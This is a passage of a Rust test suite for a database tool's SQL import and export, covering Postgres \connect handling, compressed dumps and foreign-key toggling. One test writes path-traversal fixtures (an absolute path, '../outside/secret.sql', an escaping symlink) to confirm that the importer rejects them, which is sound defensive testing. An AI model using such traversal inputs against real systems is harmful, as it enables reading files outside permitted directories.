                    .push((self.db_name.clone(), format!("BULK:{}", sql.trim())));
                Ok(1)
            }
            async fn fetch_table_data(
                &self,
                _s: Option<&str>,
                _t: &str,
                _l: u32,
                _o: u32,
                _f: Option<&str>,
                _sc: Option<&str>,
                _sd: Option<&str>,
            ) -> Result<QueryResult, AppError> {
                Ok(QueryResult::new(vec![], vec![], 0, None))
            }
            async fn fetch_schema_tree(&self) -> Result<Vec<SchemaNode>, AppError> {
                Ok(vec![])
            }
            async fn commit(&self) -> Result<(), AppError> {
                Ok(())
            }
            async fn rollback(&self) -> Result<(), AppError> {
                Ok(())
            }
            async fn cancel(&self) -> Result<(), AppError> {
                Ok(())
            }
            async fn stream_query(
                &self,
                _sql: &str,
                _c: usize,
                _tx: tokio::sync::mpsc::Sender<Chunk>,
            ) -> Result<StreamOutcome, AppError> {
                Ok(StreamOutcome {
                    rows_sent: 0,
                    stopped_early: false,
                })
            }
            fn driver_type(&self) -> Option<crate::models::DatabaseDriver> {
                Some(crate::models::DatabaseDriver::Postgres)
            }
        }

        struct MockPgConnector {
            log: Arc<Mutex<Vec<(String, String)>>>,
        }

        #[async_trait]
        impl SqlConnectionConnector for MockPgConnector {
            async fn connect_database(
                &self,
                database: &str,
            ) -> Result<Arc<dyn DatabaseConnection>, AppError> {
                Ok(Arc::new(RecordingPgConn {
                    db_name: database.to_string(),
                    log: self.log.clone(),
                    fail_open_drop: false,
                }))
            }
            fn current_database(&self) -> Option<String> {
                Some("postgres".to_string())
            }
        }

        let dir = tempfile::tempdir().unwrap();
        let sql_path = dir.path().join("employees.sql");
        std::fs::write(
            &sql_path,
            r#"-- Sample employee database
DROP DATABASE IF EXISTS employees;
CREATE DATABASE employees;
\connect employees
\echo 'ignored meta command'
CREATE TABLE employees (emp_no INT NOT NULL);
INSERT INTO employees VALUES (10001);
VACUUM ANALYZE employees;
INSERT INTO employees VALUES (10002);
"#,
        )
        .unwrap();

        let log = Arc::new(Mutex::new(Vec::new()));
        let initial_conn: Arc<dyn DatabaseConnection> = Arc::new(RecordingPgConn {
            db_name: "postgres".to_string(),
            log: log.clone(),
            fail_open_drop: false,
        });
        let connector = MockPgConnector { log: log.clone() };

        let opts = SqlImportOptions {
            connection_id: "pg-test".to_string(),
            database: None,
            schema: None,
            file_path: sql_path.to_string_lossy().to_string(),
            error_policy: "abort".to_string(),
            job_id: None,
        };

        let res = import_sql_with_connector_impl(
            initial_conn,
            &opts,
            Some(&connector),
            None::<fn(TransferProgress)>,
        )
        .await
        .expect("postgres import with non-tx + \\connect should succeed");
        assert_eq!(res.failed_statements, 0);

        let entries = log.lock().unwrap().clone();
        assert_eq!(
            entries,
            vec![
                (
                    "postgres".to_string(),
                    "-- Sample employee database\nDROP DATABASE IF EXISTS employees".to_string()
                ),
                (
                    "postgres".to_string(),
                    "CREATE DATABASE employees".to_string()
                ),
                ("employees".to_string(), "BEGIN".to_string()),
                (
                    "employees".to_string(),
                    "CREATE TABLE employees (emp_no INT NOT NULL)".to_string()
                ),
                (
                    "employees".to_string(),
                    "BULK:INSERT INTO employees VALUES\n(10001)\n;".to_string()
                ),
                ("employees".to_string(), "COMMIT".to_string()),
                (
                    "employees".to_string(),
                    "VACUUM ANALYZE employees".to_string()
                ),
                ("employees".to_string(), "BEGIN".to_string()),
                (
                    "employees".to_string(),
                    "BULK:INSERT INTO employees VALUES\n(10002)\n;".to_string()
                ),
                ("employees".to_string(), "COMMIT".to_string()),
            ]
        );

        // Verify helpful hint when DROP DATABASE fails on currently open DB
        let fail_conn: Arc<dyn DatabaseConnection> = Arc::new(RecordingPgConn {
            db_name: "employees".to_string(),
            log: Arc::new(Mutex::new(Vec::new())),
            fail_open_drop: true,
        });
        let err =
            import_sql_with_connector_impl(fail_conn, &opts, None, None::<fn(TransferProgress)>)
                .await
                .unwrap_err()
                .to_string();
        assert!(
            err.contains("maintenance database"),
            "expected helpful hint in error, got: {}",
            err
        );
    }

    #[tokio::test]
    async fn test_import_sql_jails_source_directives_to_root_parent_dir() {
        use crate::services::sql_transfer::pre_scan_sql_sources;

        let parent = tempfile::tempdir().unwrap();
        let root_dir = parent.path().join("import_root");
        let sub_dir = root_dir.join("sub");
        let outside_dir = parent.path().join("outside");
        std::fs::create_dir_all(&sub_dir).unwrap();
        std::fs::create_dir_all(&outside_dir).unwrap();

        let outside_sql = outside_dir.join("secret.sql");
        std::fs::write(&outside_sql, "INSERT INTO items VALUES (99);\n").unwrap();

        // 1. Absolute path outside root_dir must be rejected by import_sql_impl and ignored by pre_scan
        let abs_main = root_dir.join("abs_main.sql");
        std::fs::write(
            &abs_main,
            format!(
                "CREATE TABLE items (id INT);\nsource {};\n",
                outside_sql.to_string_lossy()
            ),
        )
        .unwrap();
        let (_, total_files) = pre_scan_sql_sources(&abs_main).unwrap();
        assert_eq!(
            total_files, 1,
            "pre_scan must not follow unjailed absolute source"
        );

        let conn = SqliteConnection::open_in_memory().unwrap();
        let opts = SqlImportOptions {
            connection_id: "sqlite-jail".to_string(),
            database: None,
            schema: None,
            file_path: abs_main.to_string_lossy().to_string(),
            error_policy: "abort".to_string(),
            job_id: None,
        };
        let err = import_sql_impl(&conn, &opts, None::<fn(TransferProgress)>)
            .await
            .expect_err("unjailed absolute source directive must fail")
            .to_string();
        assert!(
            err.contains("escapes the root SQL import directory"),
            "unexpected error for unjailed absolute source: {}",
            err
        );

        // 2. Relative `..` traversal outside root_dir must be rejected
        let rel_main = root_dir.join("rel_main.sql");
        std::fs::write(&rel_main, "\\. ../outside/secret.sql\n").unwrap();
        let rel_opts = SqlImportOptions {
            file_path: rel_main.to_string_lossy().to_string(),
            ..opts.clone()
        };
        let err = import_sql_impl(&conn, &rel_opts, None::<fn(TransferProgress)>)
            .await
            .expect_err("unjailed .. source directive must fail")
            .to_string();
        assert!(
            err.contains("Invalid source directive"),
            "unexpected error for .. traversal source: {}",
            err
        );

        // 3. Symlink inside root_dir pointing outside root_dir must be rejected
        #[cfg(unix)]
        {
            let link_path = root_dir.join("escape_link.sql");
            std::os::unix::fs::symlink(&outside_sql, &link_path).unwrap();
            let sym_main = root_dir.join("sym_main.sql");
            std::fs::write(&sym_main, "source escape_link.sql;\n").unwrap();
            let sym_opts = SqlImportOptions {
                file_path: sym_main.to_string_lossy().to_string(),
                ..opts.clone()
            };
            let err = import_sql_impl(&conn, &sym_opts, None::<fn(TransferProgress)>)
                .await
                .expect_err("symlink escaping root dir must fail")
                .to_string();
            assert!(
                err.contains("escapes the root SQL import directory"),
                "unexpected error for symlink escape: {}",
                err
            );
        }

        // 4. Legitimate nested relative include inside root_dir still succeeds
        let child_sql = sub_dir.join("child.sql");
        std::fs::write(&child_sql, "INSERT INTO ok_tbl VALUES (1);\n").unwrap();
        let good_main = root_dir.join("good_main.sql");
        std::fs::write(
            &good_main,
            "CREATE TABLE ok_tbl (id INT);\nsource sub/child.sql;\n",
        )
        .unwrap();
        let conn2 = SqliteConnection::open_in_memory().unwrap();
        let good_opts = SqlImportOptions {
            file_path: good_main.to_string_lossy().to_string(),
            ..opts
        };
        let res = import_sql_impl(&conn2, &good_opts, None::<fn(TransferProgress)>)
            .await
            .expect("in-jail nested source include must succeed");
        assert_eq!(res.successful_statements, 2);
        assert_eq!(res.failed_statements, 0);
    }

    #[tokio::test]
    async fn test_export_and_import_sql_compressed_gz_and_zst_roundtrip() {
        let src_conn = SqliteConnection::open_in_memory().expect("open src sqlite");
        src_conn
            .execute_query("CREATE TABLE items (id INTEGER PRIMARY KEY, label TEXT);")
            .await
            .unwrap();
        src_conn
            .execute_query("INSERT INTO items (id, label) VALUES (1, 'alpha'), (2, 'beta');")
            .await
            .unwrap();

        let dir = tempfile::tempdir().expect("tempdir");
        for ext in ["sql.gz", "sql.zst"] {
            let dump_path = dir.path().join(format!("backup.{}", ext));
            let export_opts = SqlExportOptions {
                connection_id: "src".to_string(),
                database: None,
                schema: None,
                tables: vec!["items".to_string()],
                file_path: dump_path.to_string_lossy().to_string(),
                include_structure: true,
                include_data: true,
                include_drop_table: true,
                batch_size: Some(10),
                job_id: None,
            };
            let export_res = export_sql_impl(&src_conn, DatabaseDriver::Sqlite, &export_opts)
                .await
                .expect("compressed sql export must succeed");
            assert_eq!(export_res.total_rows, 2);
            assert!(export_res.file_size_bytes > 0);

            let dst_conn = SqliteConnection::open_in_memory().expect("open dst sqlite");
            let import_opts = SqlImportOptions {
                connection_id: "dst".to_string(),
                database: None,
                schema: None,
                file_path: dump_path.to_string_lossy().to_string(),
                error_policy: "abort".to_string(),
                job_id: None,
            };
            let import_res = import_sql_impl(&dst_conn, &import_opts, None::<fn(TransferProgress)>)
                .await
                .expect("compressed sql import must succeed");
            assert_eq!(import_res.failed_statements, 0);

            let verify = dst_conn
                .execute_query("SELECT id, label FROM items ORDER BY id;")
                .await
                .unwrap();
            assert_eq!(verify.rows.len(), 2);
            assert_eq!(verify.rows[0][1], CellValue::Text("alpha".to_string()));
            assert_eq!(verify.rows[1][1], CellValue::Text("beta".to_string()));
        }
    }

    #[tokio::test]
    async fn test_mysql_export_sql_is_portable_and_wraps_with_foreign_key_checks() {
        use crate::drivers::{Chunk, StreamOutcome};
        use crate::error::AppError;
        use crate::{ColumnMeta, QueryResult, SchemaNode};
        use async_trait::async_trait;
        use std::sync::{Arc, Mutex};

        struct RecordingMysqlConn {
            queries: Arc<Mutex<Vec<String>>>,
        }

        #[async_trait]
        impl DatabaseConnection for RecordingMysqlConn {
            async fn test_connection(&self) -> Result<u64, AppError> {
                Ok(1)
            }
            async fn execute_query(&self, sql: &str) -> Result<QueryResult, AppError> {
                self.queries.lock().unwrap().push(sql.trim().to_string());
                if sql.starts_with("SHOW CREATE TABLE") {
                    return Ok(QueryResult::new(
                        vec![
                            ColumnMeta {
                                name: "Table".to_string(),
                                data_type: "text".to_string(),
                                nullable: false,
                                is_primary_key: Some(false),
                                is_auto_increment: Some(false),
                            },
                            ColumnMeta {
                                name: "Create Table".to_string(),
                                data_type: "text".to_string(),
                                nullable: false,
                                is_primary_key: Some(false),
                                is_auto_increment: Some(false),
                            },
                        ],
                        vec![vec![
                            CellValue::Text("departments".to_string()),
                            CellValue::Text(
                                "CREATE TABLE `departments` (`dept_no` char(4) NOT NULL)"
                                    .to_string(),
                            ),
                        ]],
                        0,
                        None,
                    ));
                }
                if sql.to_uppercase().contains("FAIL_STMT") {
                    return Err(AppError::Database("simulated failure".to_string()));
                }
                Ok(QueryResult::new(vec![], vec![], 0, None))
            }
            async fn execute_bulk_sql(&self, sql: &str) -> Result<u64, AppError> {
                self.queries.lock().unwrap().push(sql.trim().to_string());
                Ok(1)
            }
            async fn fetch_table_data(
                &self,
                _s: Option<&str>,
                _t: &str,
                _l: u32,
                _o: u32,
                _f: Option<&str>,
                _sc: Option<&str>,
                _sd: Option<&str>,
            ) -> Result<QueryResult, AppError> {
                Ok(QueryResult::new(vec![], vec![], 0, None))
            }
            async fn fetch_schema_tree(&self) -> Result<Vec<SchemaNode>, AppError> {
                Ok(vec![])
            }
            async fn commit(&self) -> Result<(), AppError> {
                Ok(())
            }
            async fn rollback(&self) -> Result<(), AppError> {
                Ok(())
            }
            async fn cancel(&self) -> Result<(), AppError> {
                Ok(())
            }
            async fn stream_query(
                &self,
                _sql: &str,
                _c: usize,
                tx: tokio::sync::mpsc::Sender<Chunk>,
            ) -> Result<StreamOutcome, AppError> {
                let _ = tx
                    .send(Chunk {
                        columns: Arc::new(vec![ColumnMeta {
                            name: "dept_no".to_string(),
                            data_type: "char".to_string(),
                            nullable: false,
                            is_primary_key: Some(true),
                            is_auto_increment: Some(false),
                        }]),
                        rows: vec![vec![CellValue::Text("d001".to_string())]],
                    })
                    .await;
                Ok(StreamOutcome {
                    rows_sent: 1,
                    stopped_early: false,
                })
            }
            fn driver_type(&self) -> Option<DatabaseDriver> {
                Some(DatabaseDriver::Mariadb)
            }
        }

        let queries = Arc::new(Mutex::new(Vec::new()));
        let conn = RecordingMysqlConn {
            queries: Arc::clone(&queries),
        };
        let dir = tempfile::tempdir().unwrap();
        let dump_path = dir.path().join("employees_portable.sql");

        let export_opts = SqlExportOptions {
            connection_id: "ma-1".to_string(),
            database: None,
            schema: Some("employees".to_string()),
            tables: vec!["departments".to_string()],
            file_path: dump_path.to_string_lossy().to_string(),
            include_structure: true,
            include_data: true,
            include_drop_table: true,
            batch_size: Some(100),
            job_id: None,
        };
        export_sql_impl(&conn, DatabaseDriver::Mariadb, &export_opts)
            .await
            .unwrap();

        let dumped = std::fs::read_to_string(&dump_path).unwrap();
        assert!(dumped.starts_with("--"));
        assert!(dumped.contains("SET FOREIGN_KEY_CHECKS = 0;"));
        assert!(dumped.contains("DROP TABLE IF EXISTS `departments`;"));
        assert!(!dumped.contains("DROP TABLE IF EXISTS `employees`.`departments`"));
        assert!(dumped.contains("INSERT INTO `departments` (`dept_no`) VALUES"));
        assert!(!dumped.contains("INSERT INTO `employees`.`departments`"));
        assert!(dumped.trim_end().ends_with("SET FOREIGN_KEY_CHECKS = 1;"));

        // Import on MySQL/MariaDB disables FK checks and always restores them on success and error
        queries.lock().unwrap().clear();
        let import_opts = SqlImportOptions {
            connection_id: "ma-1".to_string(),
            database: None,
            schema: Some("appdb".to_string()),
            file_path: dump_path.to_string_lossy().to_string(),
            error_policy: "abort".to_string(),
            job_id: None,
        };
        import_sql_impl(&conn, &import_opts, None::<fn(TransferProgress)>)
            .await
            .unwrap();
        let recorded = queries.lock().unwrap().clone();
        assert!(recorded.iter().any(|q| q == "USE `appdb`"));
        let fk_off_pos = recorded
            .iter()
            .position(|q| q == "SET FOREIGN_KEY_CHECKS = 0;")
            .expect("must disable FK checks");
        let fk_on_pos = recorded
            .iter()
            .rposition(|q| q == "SET FOREIGN_KEY_CHECKS = 1;")
            .expect("must restore FK checks");
        assert!(fk_off_pos < fk_on_pos);

        // Even on error, SET FOREIGN_KEY_CHECKS = 1; must be restored
        let err_path = dir.path().join("fail.sql");
        std::fs::write(&err_path, "SELECT FAIL_STMT;").unwrap();
        queries.lock().unwrap().clear();
        let err_opts = SqlImportOptions {
            file_path: err_path.to_string_lossy().to_string(),
            ..import_opts
        };
        let _ = import_sql_impl(&conn, &err_opts, None::<fn(TransferProgress)>)
            .await
            .expect_err("must fail on simulated error");
        let err_recorded = queries.lock().unwrap().clone();
        assert!(err_recorded
            .iter()
            .any(|q| q == "SET FOREIGN_KEY_CHECKS = 1;"));
    }

    #[tokio::test]
    async fn test_sqlite_export_sql_wraps_with_pragma_foreign_keys() {
        let conn = SqliteConnection::open_in_memory().unwrap();
        conn.execute_query("CREATE TABLE t1 (id INTEGER PRIMARY KEY);")
            .await
            .unwrap();
        let dir = tempfile::tempdir().unwrap();
        let dump_path = dir.path().join("sqlite.sql");
        export_sql_impl(
            &conn,
            DatabaseDriver::Sqlite,
            &SqlExportOptions {
                connection_id: "sq-1".to_string(),
                database: None,
                schema: None,
                tables: vec!["t1".to_string()],
                file_path: dump_path.to_string_lossy().to_string(),
                include_structure: true,
                include_data: false,
                include_drop_table: true,
                batch_size: Some(100),
                job_id: None,
            },
        )
        .await
        .unwrap();
        let dumped = std::fs::read_to_string(&dump_path).unwrap();
        assert!(dumped.contains("PRAGMA foreign_keys = OFF;"));
        assert!(dumped.trim_end().ends_with("PRAGMA foreign_keys = ON;"));
    }
}
